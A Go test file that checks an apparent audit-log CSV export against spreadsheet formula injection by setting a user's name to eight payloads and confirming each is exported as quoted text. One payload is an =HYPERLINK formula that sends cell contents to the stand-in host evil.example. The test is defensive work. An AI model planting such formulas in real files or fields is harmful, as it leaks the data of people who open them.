package server_test

import (
	"encoding/csv"
	"strings"
	"testing"

	"github.com/agrigoryan/quadit/internal/store"
	"github.com/agrigoryan/quadit/internal/testdb"
)

// TestTheAuditExportRunsNothingInASpreadsheet: what someone typed (here
// their name) is exported as text, never as a formula a spreadsheet would
// run on opening the file.
func TestTheAuditExportRunsNothingInASpreadsheet(t *testing.T) {
	t.Parallel()
	testdb.Each(t, func(t *testing.T, st store.Store) {
		s := newSite(t, st)
		for _, name := range []string{`=HYPERLINK("https://evil.example?"&A1,"x")`, "+1+cmd", "-2+cmd", "@SUM(1)", "\t=1", "\r=1", "＝1+1", "＋cmd"} {
			s.call(t, s.owner, "", "PATCH", "/api/v1/auth/me", M{"name": name}, 200, nil)
			s.call(t, s.owner, "", "PUT", "/api/v1/admin/settings/auth.registration", false, 200, nil)
		}
		rows, err := csv.NewReader(strings.NewReader(s.call(t, s.owner, "", "GET", "/api/v1/admin/audit?format=csv", nil, 200, nil))).ReadAll()
		if err != nil {
			t.Fatal(err)
		}
		seen := 0
		for _, row := range rows[1:] {
			for _, cell := range row {
				if cell != "" && strings.ContainsRune("=+-@\t\r", rune(cell[0])) {
					t.Errorf("a cell a spreadsheet would run: %q", cell)
				}
			}
			if strings.HasPrefix(row[1], "'") {
				seen++
			}
		}
		if seen < 8 {
			t.Errorf("%d of the eight names were exported as text", seen)
		}
	})
}
